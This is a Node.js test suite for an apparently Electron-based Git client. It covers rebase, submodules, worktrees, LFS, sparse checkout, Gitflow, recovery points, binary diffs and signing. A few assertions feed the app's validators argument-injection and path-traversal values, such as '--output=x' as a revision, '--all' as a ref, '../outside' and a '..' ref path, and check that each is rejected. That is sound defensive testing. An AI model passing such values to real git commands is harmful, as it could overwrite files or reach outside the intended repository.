      assert.ok((await ops.refs(a)).remote.some((r) => r.name === 'backup/rb'));
      await ops.pushTo(a, 'origin', main);
      assert.equal((await ops.refs(a)).local.find((l) => l.name === main).upstream, `origin/${main}`);
    },
  );

  step('commit can skip git hooks; co-author trailer kept', async () => {
    // skip hooks
    const hook = path.join(a, '.git', 'hooks', 'pre-commit');
    fs.writeFileSync(hook, '#!/bin/sh\necho blocked by hook >&2\nexit 1\n', { mode: 0o755 });
    write(a, 'm.txt', 'hooked\n');
    await ops.stageAll(a);
    await assert.rejects(ops.commit(a, 'blocked', false), /blocked by hook/);
    await ops.commit(a, 'skips hooks\n\nCo-authored-by: Ada <ada@example.com>', false, true);
    assert.match(await ops.lastMessage(a), /Co-authored-by: Ada <ada@example.com>/);
    fs.rmSync(hook);
  });

  step(
    'interactive rebase: reorder, reword (with quotes and body), squash, drop; local changes auto-stashed',
    async () => {
      // interactive rebase: reorder, reword, squash, drop
      ib = (await ops.log(a))[0].sha;
      for (const n of ['one', 'two', 'three', 'four']) {
        write(a, `${n}.txt`, `${n}\n`);
        await commitAll(a, `add ${n}`);
      }
      const steps = await ops.rebaseCommits(a, ib);
      assert.deepEqual(
        steps.map((c) => c.subject),
        ['add one', 'add two', 'add three', 'add four'],
      );
      const [c1, c2, c3, c4] = steps;
      await assert.rejects(ops.rebaseInteractive(a, ib, [{ sha: c1.sha, action: 'squash' }]), /cannot be squashed/);
      await assert.rejects(
        ops.rebaseInteractive(a, ib, [{ sha: c1.sha, action: 'reword', message: ' ' }]),
        /Enter a message/,
      );
      write(a, 'm.txt', 'uncommitted\n');
      await ops.rebaseInteractive(a, ib, [
        { sha: c3.sha, action: 'reword', message: "add three (it's reworded)\n\nwith a body" },
        { sha: c1.sha, action: 'pick' },
        { sha: c4.sha, action: 'squash' },
        { sha: c2.sha, action: 'drop' },
      ]);
      // the branch alone: in date order, other branches' commits made in the same second could come between
      const after = await ops.log(a, 3000, { focus: [`refs/heads/${main}`] });
      assert.deepEqual(
        after.slice(0, 2).map((c) => c.subject),
        ['add one', "add three (it's reworded)"],
      );
      assert.equal(after[2].sha, ib);
      assert.equal((await ops.commitInfo(a, after[1].sha)).message, "add three (it's reworded)\n\nwith a body");
      assert.match((await ops.commitInfo(a, after[0].sha)).message, /add one[\s\S]*add four/);
      assert.ok(!fs.existsSync(path.join(a, 'two.txt')));
      assert.ok(fs.existsSync(path.join(a, 'four.txt')));
      assert.equal(read(a, 'm.txt'), 'uncommitted\n');
      assert.equal((await ops.status(a)).operation, null);
      await ops.discard(a, ['m.txt']);
    },
  );

  step('graph log can hide branches or focus on some (HEAD always shown); refs validated', async () => {
    // hide / focus branches in the graph
    await ops.createBranch(a, 'side', ib, false);
    await ops.checkout(a, 'side');
    write(a, 'side.txt', 's\n');
    await commitAll(a, 'side only');
    await ops.checkout(a, main);
    const subjects = async (view) => (await ops.log(a, 3000, view)).map((c) => c.subject);
    assert.ok((await subjects()).includes('side only'));
    assert.ok(!(await subjects({ hide: ['refs/heads/side'] })).includes('side only'));
    const focus = await subjects({ focus: ['refs/heads/side'] });
    assert.ok(focus.includes('side only'));
    assert.ok(focus.includes('add one'));
    assert.ok(!(await subjects({ focus: ['refs/remotes/backup/rb'] })).includes('side only'));
    await assert.rejects(ops.log(a, 10, { hide: ['--all'] }), /Invalid ref/);
    // notes and maintenance prefetch refs stay out of the graph and its search
    await sh('git', ['-C', a, 'notes', 'add', '-m', 'a note', 'HEAD']);
    await sh('git', ['-C', a, 'update-ref', 'refs/prefetch/remotes/origin/x', (await ops.log(a))[0].sha]);
    const graphShas = new Set((await ops.log(a)).map((c) => c.sha));
    const notesTip = (await sh('git', ['-C', a, 'rev-parse', 'refs/notes/commits'])).trim();
    assert.ok(!graphShas.has(notesTip));
    assert.equal((await ops.searchCommits(a, 'Notes added')).length, 0);
    await sh('git', ['-C', a, 'update-ref', '-d', 'refs/notes/commits']);
    await sh('git', ['-C', a, 'update-ref', '-d', 'refs/prefetch/remotes/origin/x']);
  });

  step(
    'shallow clone + fetch full history; submodules (status, init/update, clone with submodules, kept up to date after actions when enabled); worktrees (add, list, remove, force)',
    async () => {
      // shallow clone + unshallow, submodules, worktrees
      const shallowDir = path.join(tmp, 'shallow');
      await clone(`file://${up2}`, shallowDir, { depth: 1 });
      assert.equal((await ops.log(shallowDir)).length, 1);
      assert.equal((await ops.status(shallowDir)).shallow, true);
      await ops.unshallow(shallowDir);
      assert.equal((await ops.status(shallowDir)).shallow, false);
      assert.ok((await ops.log(shallowDir)).length > 1);

      const sub = path.join(tmp, 'sub');
      await init(sub);
      write(sub, 'lib.txt', 'lib\n');
      await commitAll(sub, 'lib');
      await new Promise((res, rej) =>
        require('node:child_process').execFile(
          'git',
          ['-c', 'protocol.file.allow=always', 'submodule', 'add', '-q', sub, 'vendor/lib'],
          { cwd: a },
          (e) => (e ? rej(e) : res()),
        ),
      );
      await commitAll(a, 'add submodule');
      assert.deepEqual(
        (await ops.submodules(a)).map((m) => `${m.path}:${m.state}`),
        ['vendor/lib:ok'],
      );
      const withSub = path.join(tmp, 'with-sub');
      process.env.GIT_CONFIG_COUNT = '1';
      process.env.GIT_CONFIG_KEY_0 = 'protocol.file.allow';
      process.env.GIT_CONFIG_VALUE_0 = 'always';
      await clone(a, withSub);
      assert.deepEqual(
        (await ops.submodules(withSub)).map((m) => m.state),
        ['uninitialized'],
      );
      await ops.submoduleUpdate(withSub);
      assert.deepEqual(
        (await ops.submodules(withSub)).map((m) => m.state),
        ['ok'],
      );
      assert.equal(read(withSub, 'vendor/lib/lib.txt'), 'lib\n');
      const recursed = path.join(tmp, 'recursed');
      await clone(a, recursed, { submodules: true });
      assert.equal(read(recursed, 'vendor/lib/lib.txt'), 'lib\n');
      // "Update submodules automatically": an action that moves HEAD also updates submodules
      write(sub, 'lib2.txt', 'two\n');
      await commitAll(sub, 'lib2');
      await new Promise((res, rej) =>
        require('node:child_process').execFile('git', ['pull', '-q'], { cwd: path.join(a, 'vendor/lib') }, (e) =>
          e ? rej(e) : res(),
        ),
      );
      await commitAll(a, 'bump lib');
      await ops.pull(withSub);
      await keepSubmodulesUpdated(withSub, 'pull');
      assert.ok(!fs.existsSync(path.join(withSub, 'vendor/lib/lib2.txt')), 'off by default');
      setOptions({ submodules: true });
      await keepSubmodulesUpdated(withSub, 'status');
      assert.ok(!fs.existsSync(path.join(withSub, 'vendor/lib/lib2.txt')), 'only after actions that move HEAD');
      await keepSubmodulesUpdated(withSub, 'pull');
      setOptions({ submodules: false });
      assert.equal(read(withSub, 'vendor/lib/lib2.txt'), 'two\n');
      delete process.env.GIT_CONFIG_COUNT;
      delete process.env.GIT_CONFIG_KEY_0;
      delete process.env.GIT_CONFIG_VALUE_0;

      const wtDir = path.join(tmp, 'a-side');
      await ops.addWorktree(a, wtDir, 'side', false);
      const wtNew = path.join(tmp, 'a-new');
      await ops.addWorktree(a, wtNew, 'wt-new', true, ib);
      let wts = await ops.worktrees(a);
      // Git lists C:/... on Windows; the app passes those paths back.
      const listed = (dir) => wts.find((w) => path.resolve(w.path) === dir).path;
      assert.deepEqual(wts[0], { ...wts[0], main: true, branch: main, path: listed(a) });
      assert.deepEqual(
        wts
          .slice(1)
          .map((w) => w.branch)
          .sort(),
        ['side', 'wt-new'],
      );
      await assert.rejects(ops.checkout(a, 'side'), /already (checked out|used by worktree) at/);
      write(wtNew, 'dirty.txt', 'x\n');
      await assert.rejects(ops.removeWorktree(a, listed(wtNew), false), /untracked|modified/);
      await ops.removeWorktree(a, listed(wtNew), true);
      await ops.removeWorktree(a, listed(wtDir), false);
      await assert.rejects(ops.removeWorktree(a, listed(a), true), /Not a linked worktree/);
      wts = await ops.worktrees(a);
      assert.equal(wts.length, 1);
    },
  );

  step(
    'Git LFS: track / untrack patterns in .gitattributes (git sees filter=lfs); pull with or without git-lfs',
    async (t) => {
      // Git LFS: tracking via .gitattributes works without git-lfs; pulling needs it
      const hasLfs = (await ops.lfsInfo(a)).installed;
      write(a, '.gitattributes', '*.txt text\n');
      await ops.lfsTrack(a, '*.psd');
      await ops.lfsTrack(a, 'assets/big.bin');
      await ops.lfsTrack(a, '*.psd');
      assert.equal(
        read(a, '.gitattributes'),
        '*.txt text\n*.psd filter=lfs diff=lfs merge=lfs -text\nassets/big.bin filter=lfs diff=lfs merge=lfs -text\n',
      );
      assert.deepEqual((await ops.lfsInfo(a)).patterns, ['*.psd', 'assets/big.bin']);
      const attr = await new Promise((res) =>
        require('node:child_process').execFile('git', ['check-attr', 'filter', '--', 'x.psd'], { cwd: a }, (e, out) =>
          res(out),
        ),
      );
      assert.match(attr, /x\.psd: filter: lfs/);
      await ops.lfsUntrack(a, '*.psd');
      assert.deepEqual((await ops.lfsInfo(a)).patterns, ['assets/big.bin']);
      await assert.rejects(ops.lfsTrack(a, 'two words'), /Invalid LFS pattern/);
      if (!hasLfs) await assert.rejects(ops.lfsPull(a), /git-lfs is not installed/);
      fs.rmSync(path.join(a, '.gitattributes'));
      t.diagnostic(
        `Git LFS: track / untrack patterns in .gitattributes (git sees filter=lfs); pull ${hasLfs ? 'available' : 'explains that git-lfs is missing'}`,
      );
    },
  );
});

test('sparse checkout: blobless clone of chosen folders (root files always), change folders, root files only, file patterns (non-cone, also when cloning), reapply, disable', async () => {
  // sparse checkout: clone only some folders (blobless), then change, reapply, disable
  const sps = path.join(tmp, 'sparse-src');
  await init(sps);
  for (const f of ['README.md', 'src/a.txt', 'docs/b.txt', 'other/c.txt']) {
    fs.mkdirSync(path.dirname(path.join(sps, f)), { recursive: true });
    write(sps, f, `${f}\n`);
  }
  await ops.stageAll(sps);
  await ops.commit(sps, 'Layout', false);
  await sh('git', ['-C', sps, 'config', 'uploadpack.allowFilter', 'true']);
  const listFiles = (r) =>
    fs
      .readdirSync(r, { recursive: true })
      .filter((f) => !f.startsWith('.git') && fs.statSync(path.join(r, f)).isFile())
      .map((f) => f.split(path.sep).join('/'))
      .sort();
  const spd = path.join(tmp, 'sparse');
  await clone(`file://${sps}`, spd, { sparse: ['src/'], blobless: true });
  assert.deepEqual(listFiles(spd), ['README.md', 'src/a.txt']);
  assert.equal((await sh('git', ['-C', spd, 'config', 'remote.origin.promisor'])).trim(), 'true');
  assert.deepEqual(await ops.sparseInfo(spd), { enabled: true, cone: true, paths: ['src'] });
  await ops.sparseSet(spd, ['src', 'docs/']);
  assert.deepEqual(listFiles(spd), ['README.md', 'docs/b.txt', 'src/a.txt']);
  await ops.sparseSet(spd, []);
  assert.deepEqual(listFiles(spd), ['README.md']);
  await ops.sparseSet(spd, ['/*.md', 'src/a.txt', 'other/'], false);
  assert.deepEqual(listFiles(spd), ['README.md', 'other/c.txt', 'src/a.txt']);
  assert.deepEqual(await ops.sparseInfo(spd), { enabled: true, cone: false, paths: ['/*.md', 'src/a.txt', 'other/'] });
  await ops.sparseReapply(spd);
  await ops.sparseDisable(spd);
  assert.deepEqual(listFiles(spd), ['README.md', 'docs/b.txt', 'other/c.txt', 'src/a.txt']);
  assert.deepEqual(await ops.sparseInfo(spd), { enabled: false, cone: true, paths: [] });
  const spp = path.join(tmp, 'sparse-patterns');
  await clone(`file://${sps}`, spp, { sparse: ['docs/b.txt'], sparseCone: false });
  assert.deepEqual(listFiles(spp), ['docs/b.txt']);
  const spr = path.join(tmp, 'sparse-root');
  await clone(`file://${sps}`, spr, { sparse: [] });
  assert.deepEqual(listFiles(spr), ['README.md']);
  await assert.rejects(async () => ops.sparseSet(spd, ['../outside']), /Invalid path/);
});

test('Gitflow: initialize (git-flow config), start/finish feature (auto-stashing local changes), release with tag, hotfix finished again after resolving its conflict, support branch from a tag', async () => {
  // Gitflow: init, feature, release (tagged), hotfix finished after resolving a conflict
  const gf = path.join(tmp, 'gitflow');
  await init(gf);
  write(gf, 'app.txt', 'v0\n');
  await ops.stageAll(gf);
  await ops.commit(gf, 'Initial', false);
  const prod = (await ops.status(gf)).branch;
  assert.equal((await ops.gitflowConfig(gf)).initialized, false);
  await assert.rejects(ops.gitflowStart(gf, 'feature', 'x'), /Initialize Gitflow first/);
  await ops.gitflowInit(gf, {
    master: prod,
    develop: 'develop',
    prefix: { feature: 'feature/', release: 'release/', hotfix: 'hotfix/' },
    versionTag: 'v',
  });
  const gcfg = await ops.gitflowConfig(gf);
  assert.deepEqual(
    [gcfg.initialized, gcfg.master, gcfg.develop, gcfg.prefix.release, gcfg.versionTag],
    [true, prod, 'develop', 'release/', 'v'],
  );
  assert.equal(await ops.gitflowStart(gf, 'feature', 'login'), 'feature/login');
  assert.equal((await ops.status(gf)).branch, 'feature/login');
  write(gf, 'login.txt', 'login\n');
  await ops.stageAll(gf);
  await ops.commit(gf, 'Add login', false);
  write(gf, 'login.txt', 'dirty\n');
  await ops.gitflowFinish(gf, 'feature', 'login');
  let gst = await ops.status(gf);
  assert.equal(gst.branch, 'develop');
  // uncommitted changes were stashed around the finish and are back
  assert.equal(read(gf, 'login.txt'), 'dirty\n');
  assert.equal((await ops.stashes(gf)).length, 0);
  await ops.discard(gf, ['login.txt']);
  assert.equal(
    (await ops.refs(gf)).local.some((b) => b.name === 'feature/login'),
    false,
  );
  assert.match((await ops.log(gf, 1))[0].subject, /^Merge branch 'feature\/login' into develop$/);
  await assert.rejects(ops.gitflowFinish(gf, 'feature', 'login'), /No feature to finish/);
  await ops.gitflowStart(gf, 'release', '1.0');
  write(gf, 'app.txt', 'v1.0\n');
  await ops.stageAll(gf);
  await ops.commit(gf, 'Bump version', false);
  await ops.gitflowFinish(gf, 'release', '1.0', { tagMessage: 'First release' });
  const grefs = await ops.refs(gf);
  const prodSha = grefs.local.find((b) => b.name === prod).sha;
  assert.equal(grefs.tags.find((t) => t.name === 'v1.0')?.sha, prodSha);
  assert.equal(read(gf, 'app.txt'), 'v1.0\n');
  assert.equal((await ops.status(gf)).branch, 'develop');
  assert.equal(
    grefs.local.some((b) => b.name === 'release/1.0'),
    false,
  );
  // a hotfix that conflicts with develop
  write(gf, 'app.txt', 'v1.1-dev\n');
  await ops.stageAll(gf);
  await ops.commit(gf, 'Develop work', false);
  await ops.gitflowStart(gf, 'hotfix', '1.0.1');
  assert.equal((await ops.status(gf)).oid, prodSha);
  write(gf, 'app.txt', 'v1.0.1\n');
  await ops.stageAll(gf);
  await ops.commit(gf, 'Fix', false);
  await assert.rejects(ops.gitflowFinish(gf, 'hotfix', '1.0.1', { keepBranch: false }), /Finish Hotfix again/);
  assert.equal((await ops.status(gf)).operation, 'merge');
  await assert.rejects(ops.gitflowFinish(gf, 'hotfix', '1.0.1'), /merge in progress/);
  write(gf, 'app.txt', 'v1.1-dev\n');
  await ops.stage(gf, ['app.txt']);
  await ops.commit(gf, 'Merge hotfix into develop', false);
  await ops.gitflowFinish(gf, 'hotfix', '1.0.1');
  const hrefs = await ops.refs(gf);
  assert.ok(hrefs.tags.some((t) => t.name === 'v1.0.1'));
  assert.equal(
    hrefs.local.some((b) => b.name === 'hotfix/1.0.1'),
    false,
  );
  assert.equal(read(gf, 'app.txt'), 'v1.1-dev\n');
  // support branches start from a tag and are never finished
  assert.equal(await ops.gitflowStart(gf, 'support', '1.x', 'v1.0'), 'support/1.x');
  assert.equal((await ops.status(gf)).oid, (await ops.refs(gf)).tags.find((t) => t.name === 'v1.0').sha);
  await assert.rejects(ops.gitflowFinish(gf, 'support', '1.x'), /not finished/);
  await assert.rejects(ops.gitflowStart(gf, 'support', '2.x', 'v9'), /does not exist/);
  await assert.rejects(ops.gitflowInit(gf, { master: 'nope', develop: 'develop' }), /no branch named nope/);
});

test('ignore several files at once (one .gitignore entry each, no duplicates)', async () => {
  // ignoring several selected files at once
  const ign = path.join(tmp, 'ign');
  await init(ign);
  write(ign, '.gitignore', 'node_modules/\n');
  await ops.ignore(ign, ['/a.log', '/b.log', '/a.log', 'node_modules/']);
  assert.equal(fs.readFileSync(path.join(ign, '.gitignore'), 'utf8'), 'node_modules/\n/a.log\n/b.log\n');
  await assert.rejects(ops.ignore(ign, ['ok', 'two\nlines']), /Invalid pattern/);
});

test('recovery points: branch and removed commits recorded, changes since, restore files (saving a point first), put the branch back, delete; only recovery refs accepted', async () => {
  const r = path.join(tmp, 'recover');
  await init(r);
  write(r, 'a.txt', 'one\n');
  write(r, 'gone.txt', 'gone\n');
  await commitAll(r, 'first');
  const first = (await sh('git', ['-C', r, 'rev-parse', 'HEAD'])).trim();
  const main = (await sh('git', ['-C', r, 'branch', '--show-current'])).trim();
  await ops.createBranch(r, 'side', null, true);
  write(r, 'side.txt', 'side\n');
  await commitAll(r, 'on side');
  const side = (await sh('git', ['-C', r, 'rev-parse', 'HEAD'])).trim();
  await ops.checkout(r, main);
  await ops.deleteBranch(r, 'side', true);
  write(r, 'a.txt', 'edited\n');
  write(r, 'new.txt', 'untracked\n');
  fs.rmSync(path.join(r, 'gone.txt'));
  const { ref } = await ops.recoveryPoint(r, 'deleting branch side', [side]);
  const [p] = await ops.recoveryPoints(r);
  assert.equal(p.ref, ref);
  assert.equal(p.label, 'deleting branch side');
  assert.equal(p.branch, main);
  assert.equal(p.head, first);
  assert.deepEqual(p.removed, [side]);

  // An agent throws the work away and commits something else.
  await sh('git', ['-C', r, 'reset', '--hard', '-q']);
  fs.rmSync(path.join(r, 'new.txt'));
  write(r, 'later.txt', 'later\n');
  await commitAll(r, 'later');
  const changes = await ops.recoveryChanges(r, ref);
  assert.deepEqual(changes.map((c) => `${c.status} ${c.path}`).sort(), [
    'A gone.txt',
    'A later.txt',
    'D new.txt',
    'M a.txt',
  ]);

  // Restore one file: only it changes, the branch stays, and a point keeps what it overwrote.
  const one = await ops.restoreRecoveryFiles(r, ref, ['new.txt']);
  assert.equal(read(r, 'new.txt'), 'untracked\n');
  assert.equal(read(r, 'a.txt'), 'one\n');
  assert.equal((await ops.recoveryPoints(r))[0].ref, one.recoveryPoint);
  await assert.rejects(ops.restoreRecoveryFiles(r, ref, ['later.txt']), /None of those files/);

  // Put main back: its commit and the whole working copy as they were.
  await ops.rollbackToRecovery(r, ref);
  assert.equal((await sh('git', ['-C', r, 'rev-parse', 'HEAD'])).trim(), first);
  assert.equal(read(r, 'a.txt'), 'edited\n');
  assert.equal(read(r, 'new.txt'), 'untracked\n');
  assert.equal(fs.existsSync(path.join(r, 'gone.txt')), false);
  // The commit made since is kept by the point saved before rolling back.
  const [back] = await ops.recoveryPoints(r);
  assert.equal(back.label, `putting ${main} back to before deleting branch side`);
  assert.equal(fs.existsSync(path.join(r, 'later.txt')), false);
  assert.equal(await sh('git', ['-C', r, 'show', `${back.ref}:later.txt`]), 'later\n');
  assert.equal(await sh('git', ['-C', r, 'log', '-1', '--format=%s', back.head]), 'later\n');

  // Only on the point's branch.
  await ops.createBranch(r, 'other', null, false);
  await sh('git', ['-C', r, 'stash', '-u', '-q']);
  await ops.checkout(r, 'other');
  await assert.rejects(ops.rollbackToRecovery(r, ref), new RegExp(`Check out ${main} first`));

  await ops.deleteRecoveryPoint(r, ref);
  assert.equal(
    (await ops.recoveryPoints(r)).some((x) => x.ref === ref),
    false,
  );
  for (const bad of ['refs/heads/main', 'refs/git-octa/recovery/../heads/main', 'HEAD'])
    await assert.rejects(ops.deleteRecoveryPoint(r, bad), /Invalid recovery point/);
});

test('recovery points stay however old; the space only they keep; clean up the older ones or all of them', async () => {
  const r = path.join(tmp, 'recover-clean');
  await init(r);
  write(r, 'a.txt', 'one\n');
  await commitAll(r, 'first');
  assert.equal(await ops.recoveryDiskUsage(r), null, 'no points, nothing to measure');
  // A point from 2000, made the way recoveryPoint makes them.
  const tree = (await sh('git', ['-C', r, 'write-tree'])).trim();
  const old = (
    await sh('git', ['-C', r, 'commit-tree', '-m', 'Recovery point: before something old', tree], {
      GIT_COMMITTER_DATE: '2000-01-01T00:00:00Z',
    })
  ).trim();
  await sh('git', ['-C', r, 'update-ref', 'refs/git-octa/recovery/2000-01-01', old]);
  write(r, 'only-in-point.txt', 'x'.repeat(5000));
  await ops.recoveryPoint(r, 'a new one');
  const [newest, oldest] = await ops.recoveryPoints(r);
  assert.equal(newest.label, 'a new one');
  assert.equal(oldest.label, 'something old', 'a new point leaves old ones alone');
  assert.ok((await ops.recoveryDiskUsage(r)) > 0, 'the untracked file only the point keeps takes space');

  assert.equal(await ops.deleteRecoveryPoints(r, Date.UTC(2001, 0, 1) / 1000), 1);
  assert.deepEqual(
    (await ops.recoveryPoints(r)).map((p) => p.label),
    ['a new one'],
  );
  assert.equal(await ops.deleteRecoveryPoints(r, 0), 1);
  assert.deepEqual(await ops.recoveryPoints(r), []);
  assert.equal(await ops.deleteRecoveryPoints(r), 0);
  for (const bad of [-1, Number.NaN, '5']) await assert.rejects(ops.deleteRecoveryPoints(r, bad), /Invalid/);
});

test('several commits: combined diff for a contiguous range or two commits, cherry-pick N, revert N, one patch, squash N (messages combined), drop N, move N up / down', async () => {
  // several selected commits: combined diff, cherry-pick, revert, patch, squash, drop
  const mc = path.join(tmp, 'multi');
  await init(mc);
  for (const n of [1, 2, 3, 4, 5]) {
    write(mc, `f${n}.txt`, `${n}\n`);
    await ops.stageAll(mc);
    await ops.commit(mc, `C${n}\n\nbody ${n}`, false);
  }
  const mlog = await ops.log(mc); // newest first: C5..C1
  const bySubject = (n) => mlog.find((c) => c.subject === `C${n}`);
  assert.deepEqual(combinedRange([bySubject(4), bySubject(3), bySubject(2)]), {
    from: bySubject(1).sha,
    to: bySubject(4).sha,
  });
  assert.deepEqual(combinedRange([bySubject(2), bySubject(1)]), { from: null, to: bySubject(2).sha });
  assert.deepEqual(combinedRange([bySubject(5), bySubject(2)]), { from: bySubject(2).sha, to: bySubject(5).sha });
  assert.equal(combinedRange([bySubject(5), bySubject(3), bySubject(1)]), null);
  assert.deepEqual(
    (await ops.rangeFiles(mc, bySubject(1).sha, bySubject(4).sha)).map((f) => f.path),
    ['f2.txt', 'f3.txt', 'f4.txt'],
  );
  assert.deepEqual(
    (await ops.rangeFiles(mc, null, bySubject(2).sha)).map((f) => f.path),
    ['f1.txt', 'f2.txt'],
  );
  assert.match(await ops.rangeFileDiff(mc, bySubject(1).sha, bySubject(4).sha, 'f3.txt'), /^\+3$/m);
  const mpatch = await ops.formatPatches(mc, [bySubject(2).sha, bySubject(4).sha]);
  assert.equal((mpatch.match(/^Subject: /gm) ?? []).length, 2);
  // cherry-pick C2 and C4 onto a branch from C1, then revert both
  await ops.createBranch(mc, 'side', bySubject(1).sha, true);
  await ops.cherryPickMany(mc, [bySubject(2).sha, bySubject(4).sha]);
  assert.deepEqual(
    (await ops.log(mc, 10, { focus: ['refs/heads/side'] })).map((c) => c.subject),
    ['C4', 'C2', 'C1'],
  );
  const picked2 = (await ops.log(mc, 2, { focus: ['refs/heads/side'] })).map((c) => c.sha);
  await ops.revertMany(mc, picked2);
  assert.deepEqual(
    fs
      .readdirSync(mc)
      .filter((f) => f.endsWith('.txt'))
      .sort(),
    ['f1.txt'],
  );
  const mainName = (await ops.refs(mc)).local.find((b) => b.name !== 'side').name;
  await ops.checkout(mc, mainName);
  const mainOnly = { focus: [`refs/heads/${mainName}`] };
  // squash C2..C4 into one commit, then drop C5
  let branch = await ops.rebaseCommits(mc, bySubject(1).sha);
  assert.throws(() => planRebase(branch, new Set([bySubject(2).sha, bySubject(4).sha]), 'squash'), /contiguous/);
  assert.throws(() => planRebase(branch, new Set([bySubject(1).sha]), 'drop'), /current branch/);
  await ops.rebaseInteractive(
    mc,
    bySubject(1).sha,
    planRebase(branch, new Set([2, 3, 4].map((n) => bySubject(n).sha)), 'squash'),
  );
  let squashed = await ops.log(mc, 10, mainOnly);
  assert.deepEqual(
    squashed.map((c) => c.subject),
    ['C5', 'C2', 'C1'],
  );
  assert.match((await ops.commitInfo(mc, squashed[1].sha)).message, /^C2\n\nbody 2\n\nC3\n\nbody 3\n\nC4\n\nbody 4$/);
  branch = await ops.rebaseCommits(mc, squashed[2].sha);
  await ops.rebaseInteractive(mc, squashed[2].sha, planRebase(branch, new Set([squashed[0].sha]), 'drop'));
  assert.deepEqual(
    (await ops.log(mc, 10, mainOnly)).map((c) => c.subject),
    ['C2', 'C1'],
  );
  assert.deepEqual(
    fs
      .readdirSync(mc)
      .filter((f) => f.endsWith('.txt'))
      .sort(),
    ['f1.txt', 'f2.txt', 'f3.txt', 'f4.txt'],
  );
  // move commits up / down: C3 and C4 go above C5, then C5 back below them... on a fresh line of commits
  for (const n of [6, 7, 8]) {
    write(mc, `f${n}.txt`, `${n}\n`);
    await ops.stageAll(mc);
    await ops.commit(mc, `C${n}`, false);
  }
  const line = async () => (await ops.log(mc, 10, mainOnly)).map((c) => c.subject);
  const at = async (subject) => (await ops.log(mc, 10, mainOnly)).find((c) => c.subject === subject);
  let six = await at('C6');
  await ops.rebaseInteractive(
    mc,
    six.parents[0],
    planMove(await ops.rebaseCommits(mc, six.parents[0]), new Set([six.sha, (await at('C7')).sha]), 'up'),
  );
  assert.deepEqual(await line(), ['C7', 'C6', 'C8', 'C2', 'C1']);
  const eight = await at('C8');
  const below = (await at('C2')).sha;
  assert.throws(() => planMove([], new Set([eight.sha]), 'down'), /current branch/);
  await ops.rebaseInteractive(
    mc,
    below,
    planMove(await ops.rebaseCommits(mc, below), new Set([(await at('C6')).sha, (await at('C7')).sha]), 'down'),
  );
  assert.deepEqual(await line(), ['C8', 'C7', 'C6', 'C2', 'C1']);
  const top3 = await ops.rebaseCommits(mc, below);
  assert.throws(() => planMove(top3, new Set([top3[2].sha]), 'up'), /already the newest/);
  assert.throws(() => planMove(top3, new Set([top3[0].sha, top3[2].sha]), 'up'), /contiguous/);
});

test('image / binary diffs: file versions from HEAD, index, working copy and a commit (missing side is null)', async () => {
  // image / binary diffs read each version of the file
  const img = path.join(tmp, 'img');
  await init(img);
  const png = (n) => Buffer.concat([Buffer.from('89504e470d0a1a0a', 'hex'), Buffer.alloc(n, 7), Buffer.from([0])]);
  fs.writeFileSync(path.join(img, 'logo.png'), png(10));
  await ops.stageAll(img);
  await ops.commit(img, 'Add logo', false);
  const first = (await ops.log(img))[0].sha;
  fs.writeFileSync(path.join(img, 'logo.png'), png(20));
  await ops.stage(img, ['logo.png']);
  fs.writeFileSync(path.join(img, 'logo.png'), png(30));
  const size = async (where) => (await ops.fileBlob(img, where, 'logo.png'))?.size;
  assert.deepEqual([await size('HEAD'), await size('index'), await size('worktree')], [19, 29, 39]);
  assert.equal(await size(`${first}^`), undefined);
  assert.equal(Buffer.from((await ops.fileBlob(img, first, 'logo.png')).data, 'base64').compare(png(10)), 0);
  assert.equal(await ops.fileBlob(img, 'HEAD', 'missing.png'), null);
  assert.match(parseDiff(await ops.fileDiff(img, 'logo.png', 'unstaged'))[0].binary ? 'binary' : 'text', /binary/);
  await assert.rejects(async () => ops.fileBlob(img, '--output=x', 'logo.png'), /Invalid revision/);
});

test('huge files: only their size is read for previews, and output over a limit stops git with an error', async () => {
  const { BLOB_PREVIEW, FILE_TEXT_LIMIT } = require(APP + '/electron/git/shared.js');
  const { git } = require(APP + '/electron/git/run.js');
  const big = path.join(tmp, 'big');
  await init(big);
  fs.writeFileSync(path.join(big, 'dump.bin'), Buffer.alloc(BLOB_PREVIEW + 1, 1));
  fs.writeFileSync(path.join(big, 'huge.txt'), 'x'.repeat(FILE_TEXT_LIMIT + 1));
  await commitAll(big, 'Add big files');
  for (const where of ['HEAD', 'index', 'worktree']) {
    assert.deepEqual(await ops.fileBlob(big, where, 'dump.bin'), { size: BLOB_PREVIEW + 1, data: null });
    assert.deepEqual(await ops.fileText(big, where, 'huge.txt'), { size: FILE_TEXT_LIMIT + 1, tooLarge: true });
  }
  for (const raw of [true, false])
    await assert.rejects(git(big, ['cat-file', 'blob', 'HEAD:huge.txt'], { raw, maxBytes: 1024 }), (e) => {
      assert.equal(e.tooLarge, true);
      assert.match(e.message, /too large to show/);
      return true;
    });
});

test('commit signing: generate a GPG key (4096-bit, passphrase via stdin); SSH and GPG signing by default or per commit, signed tags, signature status and details, keys, public key, global or repo config', async () => {
  // commit signing with throwaway SSH and GPG keys (nothing outside tmp)
  const sig = path.join(tmp, 'sig');
  await init(sig);
  await sh('ssh-keygen', ['-q', '-t', 'ed25519', '-N', '', '-C', 'test@example.com', '-f', path.join(tmp, 'sshkey')]);
  await ops.setSigningConfig(
    sig,
    {
      format: 'ssh',
      key: path.join(tmp, 'sshkey.pub'),
      signCommits: true,
      signTags: false,
      program: '',
      sshProgram: '',
    },
    false,
  );
  assert.deepEqual(await ops.signingConfig(sig), {
    format: 'ssh',
    key: path.join(tmp, 'sshkey.pub'),
    signCommits: true,
    signTags: false,
    program: '',
    sshProgram: '',
  });
  write(sig, 's.txt', 'one\n');
  await ops.stageAll(sig);
  await ops.commit(sig, 'Signed by default', false);
  let info = await ops.commitInfo(sig, (await ops.log(sig))[0].sha);
  assert.equal(info.signature.type, 'ssh');
  assert.equal(info.signature.valid, false);
  assert.match(info.signature.message, /allowedSignersFile/);
  assert.equal(info.message, 'Signed by default');
  fs.writeFileSync(path.join(tmp, 'allowed'), `test@example.com ${read(tmp, 'sshkey.pub')}`);
  await sh('git', ['-C', sig, 'config', 'gpg.ssh.allowedSignersFile', path.join(tmp, 'allowed')]);
  info = await ops.commitInfo(sig, info.sha);
  assert.deepEqual(
    [info.signature.valid, info.signature.signer, info.signature.message],
    [true, 'test@example.com', 'Good signature'],
  );
  write(sig, 's.txt', 'two\n');
  await ops.stageAll(sig);
  await ops.commit(sig, 'Not signed', false, false, false);
  assert.equal((await ops.commitInfo(sig, (await ops.log(sig))[0].sha)).signature, null);
  assert.equal(await ops.publicKey(sig), read(tmp, 'sshkey.pub').trim());
  await ops.createTag(sig, 'v-signed', info.sha, 'Signed tag', true);
